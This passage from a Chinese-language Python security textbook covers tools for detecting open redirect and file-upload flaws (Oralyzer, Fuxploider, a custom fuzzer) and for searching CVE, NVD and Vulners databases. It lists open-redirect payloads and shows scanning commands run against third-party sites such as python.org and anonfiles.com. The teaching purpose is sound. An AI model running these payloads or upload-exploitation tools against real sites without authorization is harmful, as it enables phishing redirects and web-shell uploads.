在 nmap 命令的输出中，我们可以看到，作为执行 http-sql-injection 脚本的结果，它检测到了与我们正在分析的域名相关的特定查询中可能存在的 SQL 注入。

在本节中，我们回顾了用于检测 SQL 注入漏洞的主要工具，例如 sqlmap 和 nmap http-sql-injection 脚本。这些工具以简单的方式实现了自动化检测我们站点上正在使用的参数中此类漏洞的过程，而这些漏洞很容易被攻击者利用。

我们将继续分析检测 Web 应用程序漏洞的过程，例如开放重定向和文件上传安全问题。

## 自动化检测 Web 应用程序漏洞的过程

在本节中，我们将分析其他漏洞，例如开放重定向和文件上传安全问题，以及在与渗透测试任务相关的 Python 生态系统中可以找到的工具。

### 检测开放重定向漏洞

开放重定向是一种漏洞，允许远程攻击者将受害者重定向到任意 URL。该漏洞的存在是由于 lib/http/server.py 中对用户提供的数据清理不当，因为缺乏对 URI 路径开头多个斜杠字符的保护。远程攻击者可以创建一个指向受信任网站的链接，但当点击时，会将受害者重定向到任意域名。

成功利用此漏洞可能允许远程攻击者执行网络钓鱼攻击并窃取潜在的敏感信息。

Oralyzer (https://github.com/r0075h3ll/Oralyzer) 是一个 Python 脚本，它使用模糊测试技术来检查网站中的开放重定向漏洞。我们可以使用以下命令安装此工具：

```
$ git clone https://github.com/r0075h3ll/Oralyzer.git
$ pip install -r requirements.txt
```

使用以下命令，我们可以查看该工具提供的选项：

```
$ python oralyzer.py -h
Oralyzer
usage: oralyzer.py [-h] [-u URL] [-l PATH] [-crlf] [-p PAYLOAD] [--proxy]
                  [--wayback]

optional arguments:
  -h, --help  show this help message and exit
  -u URL      scan single target
  -l PATH     scan multiple targets from a file
  -crlf       scan for CRLF Injection
  -p PAYLOAD  use payloads from a file
  --proxy     use proxy
  --wayback   fetch URLs from archive.org
```

该工具的作用是使用我们正在测试的网站的 URL 来测试不同的载荷。

```
http://www.google.com
http%3A%2F%2Fwww.google.com
https%3A%2F%2Fwww.google.com
//www.google.com
https:www.google.com
google.com
/\/\google.com
```

执行上述工具时，我们可以看到它如何在 python.org 域名上检测到 **基于头部的重定向** 类型的开放重定向漏洞。

```
$ python oralyzer.py -u https://python.org
[!] Appending payloads just after the URL
[!] Infusing payloads
[+] Header Based Redirection : https://python.org/http://www.google.com -> https://www.python.org/http://www.google.com
[+] Header Based Redirection : https://python.org/http%3A%2F%2Fwww.google.com -> https://www.python.org/http%3A%2F%2Fwww.google.com
[+] Header Based Redirection : https://python.org/https%3A%2F%2Fwww.google.com -> https://www.python.org/https%3A%2F%2Fwww.google.com
[+] Header Based Redirection : https://python.org///www.google.com -> https://www.python.org///www.google.com
```

我们可能也对开发自己的工具来检测此类漏洞感兴趣。在下面的示例中，该示例使用了 `requests` 模块并利用了不同的载荷，我们可以通过检查响应的状态码来确定网站是否存在漏洞。你可以在 `open_redirect` 文件夹中的 `test_open_redirect.py` 文件中找到以下代码：

```python
import requests
import random
import sys
target = input("Enter target URL: ")
payloads = 'payloads.txt'
user_agent = ['Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/56.0.2924.87 Safari/537.36 OPR/43.0.2442.991',
'Mozilla/5.0 (Linux; U; Android 4.2.2; en-us; A1-810 Build/JDQ39) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 Safari/534.30',
'Mozilla/5.0 (Windows NT 5.1; rv:52.0) Gecko/20100101 Firefox/52.0',
'Mozilla/5.0 (PLAYSTATION 3 4.81) AppleWebKit/531.22.8 (KHTML, like Gecko)',
'Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/61.0.3163.100 Safari/537.36 OPR/48.0.2685.52',
'Mozilla/5.0 (SMART-TV; X11; Linux armv7l) AppleWebKit/537.42 (KHTML, like Gecko) Chromium/25.0.1349.2 Chrome/25.0.1349.2 Safari/537.42',
'Mozilla/5.0 (Windows NT 6.0; WOW64; Trident/7.0; rv:11.0) like Gecko',
'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_5) AppleWebKit/601.2.7 (KHTML, like Gecko)',
'Mozilla/5.0 (PlayStation 4 5.01) AppleWebKit/601.2 (KHTML, like Gecko)']
header = {'User-Agent': random.choice(user_agent)}
```

在前面的代码中，我们导入了将要使用的模块，并声明了一个用户代理列表，可用于发起请求。接下来，我们声明一个函数，该函数将解析 URL，并针对每个载荷检查响应返回的状态码。

```python
def test_open_redirect():
    print('Loading Payloads: ' + payloads)
    f = open(payloads,'r')
    for line in f.readlines():
        payload = line.strip('\n')
        try:
            final = target+"/"+payload
            print(final)
            response = requests.get(final,headers=header)
            for resp in response.history:
                print(resp.status_code)
                if resp.status_code == 302 or resp.status_code == 301:
                    print(resp.status_code, resp.url + " [!] Vulnerable to Open Redirect")
                else:
                    print(resp.url  + '[-]Not Vulnerable')
        except Exception as e:
            print ("Invalid URL:"+str(e))
            sys.exit()
        except IOError:
            print(IOError)
test_open_redirect()
```

通过执行上述脚本，我们可以看到，如果响应代码是 301 或 302，那么我们就遇到了一个开放重定向类型的漏洞。

```
$ python test_open_redirect.py
Enter target URL: http://www.python.org
Loading Payloads: payloads.txt
http://www.python.org/http://www.google.com
301
301 http://www.python.org/http://www.google.com [!] Vulnerable to Open Redirect
http://www.python.org/http%3A%2F%2Fwww.google.com
301
301 http://www.python.org/http%3A%2F%2Fwww.google.com [!] Vulnerable to Open Redirect
http://www.python.org/https%3A%2F%2Fwww.google.com
```

当应用程序允许用户控制重定向或转发到另一个 URL 时，就会发生开放重定向漏洞。如果应用程序不验证不受信任的用户输入，攻击者就可以提供一个 URL，将毫无戒心的受害者从合法域名重定向到攻击者的网络钓鱼网站。

## 使用 Fuxploider 检测漏洞

Fuxploider (https://github.com/almandin/fuxploider) 是一个开源的渗透测试工具，它自动化了检测和利用文件上传表单缺陷的过程。

该工具能够检测允许上传的文件类型，并且能够检测哪种技术最适合在所需的 Web 服务器上上传 Web shell 或任何恶意文件。

该工具包含一个用于搜索漏洞的扫描器和另一个用于利用漏洞的模块。在 GitHub 仓库中，有安装指南和使用示例。你可以使用以下命令安装此工具：

```
$ git clone https://github.com/almandin/fuxploider.git
$ cd fuxploider
$ pip install -r requirements.txt
```

要获取基本选项和开关的列表，你可以使用以下命令：

```
$ python fuxploider.py -h
```

现在让我们看一个使用 anonfiles 服务的实际示例：

```
$ python fuxploider.py --url https://anonfiles.com --not-regex "Thi file Type is Not Supported"
```

使用前面的命令，我们获取一个名为 https://anonfiles.com 的文件上传服务的 URL，并传递一个参数，即它在上传不允许的文件类型时显示的错误消息。

## 总结

Web 应用程序中的漏洞分析是目前执行安全审计的最佳领域。本章的目标之一是了解 Python 生态系统中允许我们识别 Web 应用程序中服务器漏洞的工具，例如 sqlmap。分析的主要漏洞是 XSS 和 SQL 注入。在 SQL 注入部分，我们介绍了几种检测此类漏洞的工具，包括 sqlmap 和 Nmap 脚本。最后，我们回顾了如何使用 Oralzer 和 Fuxploider 等工具检测 Web 应用程序中的漏洞。

在本章中，我们了解了可以在网站中找到的主要漏洞，以及如何借助自动工具和 Python 脚本检测其中一些漏洞。此外，你还学习了如何检测服务器中可能影响网站安全并可能被攻击者利用的配置错误。

在下一章中，我们将回顾如何从 CVE、NVD 和 Vulners 数据库获取有关漏洞的信息。

## 问题

在结束之际，这里列出了一些问题，供你测试对本章材料的掌握程度。你可以在 *附录* 的 *评估* 部分找到答案：

1.  将恶意脚本注入网页以将用户重定向到虚假网站或收集个人信息的攻击属于哪种类型的漏洞？
2.  攻击者将 SQL 数据库命令插入基于 Web 的应用程序使用的订单表单的数据输入字段的技术是什么？
3.  哪个 **sqlmap** 选项允许获取一个交互式 shell 来与数据库交互？
4.  允许扫描 Web 应用程序中 SQL 注入的 Nmap 脚本的名称是什么？
5.  Oralyzer 和 Fuxploider 工具使用哪些技术来检测 Web 应用程序中的漏洞？

## 延伸阅读

你可以使用以下链接了解有关提到的工具以及与检测漏洞相关的其他工具的更多信息：

-   **SQL 注入速查表**：https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet
-   **在 Python 中防止 SQL 注入**：https://blog.sqreen.com/preventing-sql-injections-in-in-python
-   **一个使用 Google dorks 查找 SQL 注入漏洞的简单工具**：https://github.com/j1t3sh/SQL-Injection-Finder
-   **一个先进的跨平台工具，可自动检测和利用 SQL 注入安全漏洞**：https://github.com/r0oth3x49/ghauri
-   **一个强大的传感器工具，用于发现登录面板和 POST 表单 SQLi 扫描**：https://github.com/Mr-Robert0/Logsensor
-   **HTTP 请求走私检测工具**：https://github.com/anshumanpattnaik/http-request-smuggling
-   **本地文件包含发现和利用工具**：https://github.com/hansmach1ne/lfimap

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_430_0.png)

# 11

## 从漏洞数据库获取信息

Python 是一种语言，允许我们从初创项目扩展到复杂的数据处理应用程序，并以简单的方式支持动态网页。然而，随着应用程序复杂性的增加，从安全角度来看，潜在漏洞的引入可能对你的应用程序至关重要。

本章介绍如何从 **通用漏洞披露 (CVE)**、**国家漏洞数据库 (NVD)** 和 vulners 数据库获取有关漏洞的信息。我们将讨论主要的漏洞格式以及在 NVD 和 vulners 数据库中查找 CVE 漏洞的过程。最后，我们将学习如何使用 Pompem 等工具搜索漏洞。

本章将涵盖以下主题：

-   识别 CVE 数据库中的漏洞信息
-   在 NVD 中搜索漏洞
-   在 Vulners 数据库中搜索漏洞
-   使用 Pompem 等其他工具搜索漏洞

## 技术要求

本章的示例和源代码可在 GitHub 仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 中找到。

你需要在本地机器上安装 Python 发行版，并具备一些关于安全编码实践的基础知识。

请查看以下视频，了解代码的实际运行效果：https://packt.link/Chapter11。

## 识别与理解漏洞和利用

在本节中，我们将介绍如何理解漏洞和利用，并回顾如何在CVE数据库中识别漏洞相关信息。

漏洞是指我们应用程序代码或其生成配置中的缺陷，攻击者可以利用它来改变应用程序的行为，例如注入代码或访问私有数据。

漏洞也可能是系统安全中的弱点，可被利用以获取对该系统的访问权限。这些漏洞可以通过两种方式被利用：远程和本地。

远程攻击是从受害者计算机以外的计算机发起的攻击，而本地攻击，顾名思义，是在受害者计算机本地发起的。这些攻击基于一系列旨在获取访问权限和提升该机器权限的技术。

自动扫描器面临的主要问题之一是它们无法测试所有类型的漏洞，并且可能产生误报，这些误报需要手动调查和分析。未能检测到某些漏洞或将漏洞错误分类为低优先级，可能会对系统造成损害，因为我们很容易在公共漏洞利用数据库 https://www.exploit-db.com 中找到此类漏洞或利用。

![](img/94718076aff7986b25e38f5571b77c9e_432_0.png)

图 11.1：漏洞利用数据库

现在，我们将回顾漏洞利用的概念，并详细探讨我们可以在漏洞利用数据库中找到的一个具体利用。

## 什么是漏洞利用？

漏洞利用是利用错误、故障或弱点来导致系统或应用程序出现不良行为的软件或脚本，这使得恶意用户能够强制改变执行流程，从而让攻击者控制它。在下面的截图中，我们可以看到漏洞利用数据库中一个漏洞的详细信息。

![](img/94718076aff7986b25e38f5571b77c9e_433_0.png)

在以下URL中，https://www.exploit-db.com/exploits/51030，我们可以找到此漏洞的详细信息：

```
#Exploit Title: CVAT 2.0 - SSRF (Server Side Request Forgery)
#Exploit Author: Emir Polat
#Vendor Homepage: https://github.com/opencv/cvat
#Version: < 2.0.0
#Tested On: Version 1.7.0 - Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-122-generic x86_64)
#CVE: CVE-2022-31188
# Description:
#CVAT is an open source interactive video and image annotation tool for computer vision. Versions prior to 2.0.0 were found to be vulnerable to a Server-Side Request Forgery (SSRF) vulnerability.
#Validation has been added to the URLs used in the affected code path in version 2.0.0. Users are advised to upgrade.
```

零日漏洞是指在供应商意识到之前就被攻击者发现的软件漏洞。

## 漏洞格式

漏洞通过CVE格式进行唯一标识，该格式由MITRE公司创建。

标识符代码的格式为CVE-年份-编号；例如，CVE-2023-01标识了在2023年发现的编号为01的漏洞。有几个数据库可以查找有关现有不同漏洞的信息，其中我们重点介绍以下两个：

- CVE，代表信息安全漏洞名称的标准：https://cve.mitre.org/cve/
- NVD：https://nvd.nist.gov

通常，已发布的漏洞会通过概念验证的方式分配其相应的利用，概念验证由安全研究人员开发。这使得组织的安全管理员能够测试漏洞的真实存在性并衡量其在组织内部的影响。

CVE提供了一个漏洞数据库，这非常有用，因为除了分析相关漏洞外，它还提供了许多参考文献，我们通常可以在其中找到攻击该漏洞的利用的直接链接。

例如，如果我们在CVE中搜索openssl，它会为我们提供在使用此安全模块的特定库中发现的以下漏洞：https://cve.mitre.org/cgi-bin/cvekey.cgi?keyword=openssl：

第11章

409

### 搜索结果

有414条CVE记录与您的搜索匹配。

| 名称 | 描述 |
|---|---|
| CVE-2023-26490 | mailcow是一个容器化的电子邮件包，多个容器在一个桥接网络中链接。同步作业功能——可以通过分配必要的权限提供给标准用户——存在shell命令注入漏洞。恶意用户可以利用此漏洞获取对运行dovecot的Docker容器的shell访问权限。imapsync Perl脚本实现了此功能的所有必要功能，包括XOAUTH2身份验证机制。此代码路径创建了一个调用openssl的shell命令。然而，由于指定的用户密码的不同部分在没有任何验证的情况下被包含，因此可以简单地注入额外的shell命令。值得注意的是，新创建的mailcow账户的默认ACL在2023-03版本（2023年3月）中不包含必要的权限。临时解决方法：可以从所有邮箱用户中移除同步作业ACL，以防止创建或更改现有的同步作业。 |
| CVE-2023-23919 | Node.js <19.2.0, <18.14.1, <16.19.1, <14.21.3 中存在一个加密漏洞，在某些情况下，在可能设置OpenSSL错误堆栈的操作后未能清除该堆栈。这可能导致在后续恰好位于同一线程上的加密操作中出现误报错误。这反过来可能被用于导致拒绝服务。 |
| CVE-2023-1255 | 问题摘要：64位ARM平台的AES-XTS密码解密实现中存在一个错误，可能导致其读取超出输入缓冲区，从而导致崩溃。影响摘要：在64位ARM平台上使用AES-XTS算法的应用程序在极少数情况下可能会崩溃。AES-XTS算法通常用于磁盘加密。64位ARM平台的AES-XTS密码解密实现，如果密文大小在16字节块中为4 mod 5（例如144字节或1024字节），则会读取超出密文缓冲区末尾。如果密文缓冲区之后的内存未映射，这将触发崩溃，导致拒绝服务。如果攻击者可以控制在64位ARM上使用AES-XTS的应用程序正在解密的密文缓冲区的大小和位置，则该应用程序会受到影响。这种情况相当不可能，因此此问题的严重性为低。 |
| CVE-2023-0466 | 函数X509_VERIFY_PARAM_add0_policy()的文档说明，在进行证书验证时会隐式启用证书策略检查。然而，该函数的实现并未启用此检查，这允许具有无效或不正确策略的证书通过证书验证。由于突然启用策略检查可能会破坏现有部署，因此决定保持X509_VERIFY_PARAM_add0_policy()函数的现有行为。相反，需要 |

图 11.3：与openssl相关的CVE漏洞

在以下URL中，我们可以看到2023年发现的第一个CVE漏洞的详细信息：

```
https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-0001
```

| CVE-ID | CVE-2023-0001 | 在国家漏洞数据库（NVD）了解更多 |
|---|---|---|
| 描述 | Palo Alto Networks Cortex XDR代理在Windows设备上的一个信息泄露漏洞，允许本地系统管理员以明文形式泄露代理的管理员密码，恶意行为者随后可以使用该密码执行特权cytool命令来禁用或卸载代理。 | |
| 参考 | 注意：提供参考是为了方便读者区分漏洞。此列表并非旨在完整。 | |
| | • MISC:https://security.paloaltonetworks.com/CVE-2023-0001 | |
| | • URL:https://security.paloaltonetworks.com/CVE-2023-0001 | |
| 分配CNA | Palo Alto Networks | |
| 记录创建日期 | 20221027 | 免责声明：记录创建日期可能反映CVE ID被分配或保留的时间，并不一定表示此漏洞何时被发现、与受影响的供应商共享、公开披露或在CVE中更新。 |

图 11.4：2023年发现的第一个CVE漏洞

在CVE的详细信息中，我们可以看到漏洞的描述，包括受影响的版本和操作系统、获取更详细信息的参考链接、创建日期，以及是否已被分配进行修复。

另一个有趣的搜索服务是 https://cve.circl.lu/。该服务使你能够获取最近发现的CVE，并按供应商进行搜索。这个搜索引擎允许我们获取已注册CVE的列表以及每个CVE的详细信息，包括参考链接及其影响级别。

![](img/94718076aff7986b25e38f5571b77c9e_436_0.png)

接下来，我们可以使用Python在CIRCL和GitHub服务中进行搜索。你可以在GitHub仓库的文件 `search_cve_circl_github.py` 中找到以下代码。

```python
import urllib.request, json, sys, textwrap
import argparse
def cveSearch(cve):
    with urllib.request.urlopen('http://cve.circl.lu/api/cve/'+cve) as url:
        data = json.loads(url.read().decode())
        try:
            if data['cvss']:
                print("{} | CVSS {}".format(cve,data['cvss']))
            if data['summary']:
                print('+- Summary '+'-'*68+"\n")
            print('\n'.join(textwrap.wrap(data['summary'],80)))
            if data['exploit-db']:
                print('+- ExploitDB '+'-'*66)
                for d in data['exploit-db']:
                    print("| Title | {}".format(d['title']))
                    print("|    URL | {}".format(d['source']))
                    print("+-------+"+"-"*71)
        except (TypeError, KeyError) as e:
            pass
```

上述代码允许我们在CIRCL服务上执行搜索，并获取特定CVE的信息。例如，我们可以找到在ExploitDB数据库中发现的漏洞利用。接下来，我们实现一个函数，允许我们使用GitHub服务来查找与某个CVE相关的仓库：

```python
def githubSearch(cve):
    with urllib.request.urlopen('https://api.github.com/search/repositories?q='+cve) as url:
        data = json.loads(url.read().decode())
        try:
            print('GitHub Repositories:')
            for i in data['items']:
                print("|  Repository | {}".format(i['full_name']))
                print("|  Description | {}".format(i['description']))
                print("|    URL | {}".format(i['html_url']))
                print("-----------------------------------------------")
        except (TypeError, KeyError) as e:
            pass
```

以下执行展示了CVE-2022-1012的结果，我们可以看到该CVE的摘要和相关的GitHub仓库。

```
$ python search_cve_circl_github.py --cve CVE-2022-1012
+-- Summary ---------------------------------------------------------
------
A memory leak problem was found in the TCP source port generation
algorithm in
net/ipv4/tcp.c due to the small table perturb size. This flaw may allow an
attacker to information leak and may cause a denial of service problem.
GitHub Repositories:
| Repository | nanopathi/Linux-4.19.72_CVE-2022-1012
| Description | None
| URL | https://github.com/nanopathi/Linux-4.19.72_CVE-2022-1012
--------------------------------------------
```

现在，我们将回顾如何在NVD中搜索漏洞。

## 在NVD中搜索漏洞

在本节中，我们将了解如何在NIST的NVD中搜索和查找漏洞。

## 介绍NIST的NVD

如果我们使用NIST NVD来获取特定CVE标识符的信息，那么我们可以看到更多信息，包括漏洞的严重性、**通用漏洞评分系统（CVSS）**代码，以及根据关键级别得出的基础分数。例如，以下URL – https://nvd.nist.gov/vuln/detail/CVE-2023-0001 – 包含关于2023年发现的第一个漏洞的信息。

CVSS分数提供了一套标准标准，使得确定哪些漏洞更可能被成功利用成为可能。CVSS分数引入了一个漏洞评分系统，考虑了一组标准化且易于测量的标准。

漏洞在扫描报告中被赋予高、中或低严重性。严重性取决于CVSS分配给CVE的分数。大多数漏洞扫描器使用供应商的分数来可靠地测量严重性：

- **高**：漏洞的基础CVSS分数范围在8.0到10.0之间。
- **中**：漏洞的基础CVSS分数范围在4.0到7.9之间。
- **低**：漏洞的基础CVSS分数范围在0.0到3.9之间。

CVSS旨在评估漏洞的影响，由以下三个主要指标组组成：

- **基础组**：这些是漏洞的特征，独立于时间和环境。
- **时间组**：这些是漏洞的特征，随时间变化。
- **环境组**：这些是漏洞的特征，与用户环境相关。

CVSS的第3版旨在更改某些指标并添加一些新指标——例如，范围指标，它试图补充基础指标的全局评估，并根据漏洞利用所影响的权限和资源为结果赋予一个值。

通过此分析，你可以观察到任何用户都可以利用的不同漏洞，因为它们可以通过互联网访问。稍后，我们将学习如何使用不同的搜索引擎来搜索这些漏洞。

## 搜索漏洞

寻找漏洞的另一种方法是研究公共记录。例如，CVE Details – https://www.cvedetails.com – 是一个服务，你可以在方便的图形界面中找到关于常见漏洞的数据。该网站按供应商、产品、注册日期和漏洞类型组织其类别。在那里，你将找到所有最新的公共漏洞，并且可以精确地过滤信息。在下面的截图中，我们可以看到所有漏洞的当前CVSS分数分布。

![](img/94718076aff7986b25e38f5571b77c9e_439_0.png)

图11.6：所有漏洞的CVSS分数分布

此外，CVE Details还提供有关所讨论CVE漏洞的附加数据，例如严重性或关键级别。此级别由CVSS代码确定，这是一个代表漏洞关键级别的数值。

CVE Details是补充官方CVE安全计划网站的合适替代方案，因为它提供了比该网站更详细的每个错误信息。

显然，已被检测到的恶意包已被PyPI安全团队从仓库中移除，但我们未来可能会遇到此类情况。

接下来，我们可以使用Python在NVD中进行搜索。你可以在GitHub仓库的文件 `cve_search_nvd_database.py` 中找到以下代码。

```python
import requests
import re
import sys

def get_cve_info(query):
    nvd_url = f"https://nvd.nist.gov/vuln/search/results?form_type=Advanced&results_type=overview&query={query}&search_type=all"
    response = requests.get(nvd_url)
    if response.status_code == 200:
        html_content = response.text
        cve_ids = re.findall(r'href="/vuln/detail/CVE-(.*?)"', html_content)
        if cve_ids:
            cve_ids.sort()
            print("\nCVEs found for", query, ":")
            for cve_id in cve_ids:
                cve_url = f"https://www.cvedetails.com/cve/CVE-{cve_id}"
                cve_response = requests.get(cve_url)
                if cve_response.status_code == 200:
                    cve_html_content = cve_response.text
                    cve_summary = re.search(r'<div class="cvedetailssummary">(.*?)</div>', cve_html_content, re.DOTALL).group(1)
                    print("\n", cve_id, ":", cve_summary)
```

在前面的代码中，我们定义了一个函数，允许我们使用NVD来搜索我们作为参数传递的单词。对于找到的每个CVE，我们所做的就是查询cvedetail.com服务以获取漏洞的描述。我们完成了前面的脚本，构建了我们的主程序，其中包含有关其执行所需参数的信息。

```python
if __name__ == '__main__':
    if len(sys.argv) == 2 and sys.argv[1] == '-h':
        print("\n" 'Usage mode: python cve_search_nvd_database.py <term_search>')
        print('Example: python3 cve_search_nvd_database.py "vsFTPd 2.3.4"\n')
```

sys.exit()
elif len(sys.argv) != 2:
    print("\n" '使用模式：python cve_search_nvd_database.py -h 获取帮助\n')
    sys.exit()
query = sys.argv[1]
get_cve_info(query)
```

以下执行展示了搜索与 openssl 相关漏洞的结果。

```
$ python cve_search_nvd_database.py "openssl"
CVEs found for openssl :
2022-0517 :
Mozilla VPN 可以从一个不安全的目录加载 OpenSSL 配置文件。拥有有限权限的用户或攻击者可以利用此漏洞以 SYSTEM 权限启动任意代码。此漏洞影响 Mozilla VPN < 2.7.1。
发布日期：2022-12-22  最后更新日期：2022-12-29
2023-3358 :
OpenSSL 支持通过旧版 EVP_CIPHER_meth_new() 函数及相关函数调用来创建自定义密码。此函数在 OpenSSL 3.0 中已被弃用，鼓励应用程序作者使用新的提供者机制来实现自定义密码。OpenSSL 3.0.0 到 3.0.5 版本错误地处理传递给 EVP_EncryptInit_ex2()、EVP_DecryptInit_ex2() 和 EVP_CipherInit_ex2() 函数（以及其他类似命名的加密和解密初始化函数）的旧版自定义密码。它没有直接使用自定义密码，而是错误地尝试从可用的提供者中获取等效密码。等效密码是基于传递给 EVP_CIPHER_meth_new() 的 NID 来查找的。此 NID 应该代表给定密码的唯一 NID。但是，应用程序可能在调用 EVP_CIPHER_meth_new() 时错误地将 NID_undef 作为此值传递。当以这种方式使用 NID_undef 时，OpenSSL 加密/解密初始化函数会将 NULL 密码匹配为等效密码，并从可用的提供者中获取它。如果已加载默认提供者（或已加载提供此密码的第三方提供者），此操作将成功。使用 NULL 密码意味着明文将作为密文输出。只有当应用程序使用 NID_undef 调用 EVP_CIPHER_meth_new() 并随后在加密/解密初始化函数调用中使用它时，才会受到此问题的影响。仅使用 SSL/TLS 的应用程序不受此问题影响。已在 OpenSSL 3.0.6 中修复（受影响版本 3.0.0-3.0.5）。
发布日期：2022-10-11  最后更新日期：2022-12-13
```

该工具还提供了通过 CVE 标识符进行搜索的可能性。

```
$ python cve_search_nvd_database.py "CVE-2023-0001"
CVEs found for CVE-2023-0001 :
2023-0001 :
Palo Alto Networks Cortex XDR 代理在 Windows 设备上的一个信息泄露漏洞，允许本地系统管理员以明文形式泄露代理的管理员密码，恶意行为者随后可以利用该密码执行特权 cytool 命令来禁用或卸载代理。
发布日期：2023-02-08  最后更新日期：2023-02-18
```

接下来，我们将回顾如何使用 Vulners 服务和 API 来搜索漏洞。

## 在 Vulners 数据库中搜索漏洞

在本节中，我们将了解如何在 Vulners 数据库中查找漏洞。

Vulners – https://pypi.org/project/vulners – 是一个用于 Vulners 数据库的 Python 库，它提供搜索功能、数据检索、归档以及用于集成目的的 API 漏洞扫描。使用此库，您可以创建安全工具并访问全球最大的安全数据库。由于该包在 PyPI 上可用，您可以使用以下命令进行安装：

```
$ pip install vulners
```

所有集合都列在 https://vulners.com/#stats。例如，我们可以在 https://vulners.com/search?query=cvss.score:[6%20TO%2010]%20AND%20order:published 搜索具有高 CVSS 分数的漏洞。

![](img/94718076aff7986b25e38f5571b77c9e_443_0.png)

此外，我们可以搜索 Linux 漏洞：https://vulners.com/search?query=bulletinFamily:unix%20order:published。

重要的是要记住，要从 Python 使用 Vulners API，我们需要注册并获取 API 密钥来查询 API。以下脚本允许您测试 Python API 提供的一些方法，以获取有关特定漏洞的信息。

您可以在 GitHub 仓库的 search_vulners.py 文件中找到以下代码。

```
import vulners
vulners_api = vulners.Vulners(api_key="API_KEY")
openssl = vulners_api.find_all(query="openssl", limit=5)
for i, val in enumerate(openssl):
    for key,value in val.items():
        print(key,":",value)
CVE_2023_001 = vulners_api.document("CVE-2023-0001")
for key,value in CVE_2023_001.items():
    print(key,":",value)
references = vulners_api.get_bulletin_references("CVE-2023-0001")
for key,value in references.items():
    for key,val in enumerate(value):
        for key,value in val.items():
            print(key,":",value)
```

在前面的脚本中，我们使用 Vulners API 通过 CVE 标识符获取文档信息，并获取漏洞的参考信息。

以下执行是部分输出，其中获取了 2023 年找到的第一个 CVE 标识符的信息。

```
id : CVE-2023-0001
type : cve
bulletinFamily : NVD
title : CVE-2023-0001
description : Palo Alto Networks Cortex XDR 代理在 Windows 设备上的一个信息泄露漏洞，允许本地系统管理员以明文形式泄露代理的管理员密码，恶意行为者随后可以利用该密码执行特权 cytool 命令来禁用或卸载代理。
published : 2023-02-08T18:15:00
modified : 2023-02-18T20:41:00
cvss : {'score': 0.0, 'vector': 'NONE'}
href : https://web.nvd.nist.gov/view/vuln/detail?vulnId=CVE-2023-0001
cvelist : ['CVE-2023-0001']
lastseen : 2023-02-18T21:42:56
enchantments : {'vulnersScore': 'PENDING'}
lastseen : 2023-02-18T22:22:16
description : Palo Alto Networks Cortex XDR 代理在 Windows 设备上的一个信息泄露漏洞，允许本地系统管理员以明文形式泄露代理的管理员密码，恶意行为者随后可以利用该密码执行特权 cytool 命令来禁用或卸载代理。
**解决方法：**
此问题没有已知的解决方法。
cvss3 : {'exploitabilityScore': 0.8, 'cvssV3': {'baseSeverity': 'MEDIUM', 'confidentialityImpact': 'HIGH', 'attackComplexity': 'LOW', 'scope': 'UNCHANGED', 'attackVector': 'LOCAL', 'availabilityImpact': 'HIGH', 'integrityImpact': 'HIGH', 'privilegesRequired': 'HIGH', 'baseScore': 6.7, 'vectorString': 'CVSS:3.1/AV:L/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H', 'version': '3.1', 'userInteraction': 'NONE'}, 'impactScore': 5.9}
published : 2023-02-08T17:00:00
type : paloalto
title : Cortex XDR 代理：代理管理员密码的明文泄露
bulletinFamily : software
cvss2 : {}
cvelist : ['CVE-2023-0001']
modified : 2023-02-08T17:00:00
id : PA-CVE-2023-0001
href : https://securityadvisories.paloaltonetworks.com/CVE-2023-0001
cvss : {'score': 0.0, 'vector': 'NONE'}
lastseen : 2023-02-18T22:22:16
description : Palo Alto Networks Cortex XSOAR 服务器软件中的一个文件泄露漏洞，使能够访问 Web 界面的经过身份验证的用户可以从服务器读取本地文件。
```

接下来，我们将回顾如何使用 Pompem 等其他工具搜索漏洞。

## 使用 Pompem 搜索漏洞

在本节中，我们将了解如何使用 Pompem 等其他工具查找漏洞。由于不可能始终掌握所有主要系统和服务器已发现的所有漏洞和利用的最新信息，因此存在大型数据库负责记录所有这些安全缺陷，以便任何人都可以查阅。这些数据库通常是开源的。因此，有一些工具旨在帮助我们更方便地在这些数据库中执行查询。

Pompem (https://github.com/rfunix/Pompem) 是我们目前能找到的最完整的工具之一，可用于搜索各类平台和服务器的漏洞与利用代码。这款用 Python 开发的工具，能自动在最重要的数据库中搜索各种漏洞和利用代码，例如：

- PacketStorm
- CXSecurity
- ZeroDay
- Vulners
- NVD
- WPScan Vulnerability Database

此外，它还拥有一个先进的搜索系统，旨在帮助道德黑客和安全研究人员开展工作。要在你的计算机上安装 Pompem，只需在控制台中运行以下命令：

```
$ pip install -r requirements.txt
```

安装向导本身会负责分析系统，并下载和安装此工具运行所需的一切。此应用程序兼容 **virtualenv**，因此我们可以将整个应用程序和所有依赖项与 Python 生态系统的其余部分隔离。

一旦我们安装并准备好一切，就可以开始使用此工具了。我们要做的第一件事是查看程序的帮助信息，以了解其工作原理：

```
$ python pompem.py -h
Options:
  -h, --help            show this help message and exit
  -s, --search <keyword,keyword,keyword>  text for search
  --txt                 Write txt File
  --html                Write html File
```

简而言之，最重要的是使用 -s 参数搜索一个或多个关键词，以及使用 -txt 和 -html 参数选择我们希望导出信息的格式。例如，如果我们想搜索 Python 中的漏洞，并将结果保存为 HTML，具体命令将是：

```
$ python pompem.py -s Python -html
+Date          Description          Url
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
+ 2023-03-07 | Ubuntu Security Notice USN-5931-1 | https://packetstormsecurity.com/files/171278/Ubuntu-Security-Notice-USN-5931-1.html
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
+ 2023-03-07 | Ubuntu Security Notice USN-5930-1 | https://packetstormsecurity.com/files/171277/Ubuntu-Security-Notice-USN-5930-1.html
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
+-----------------------------------------------------------------------+
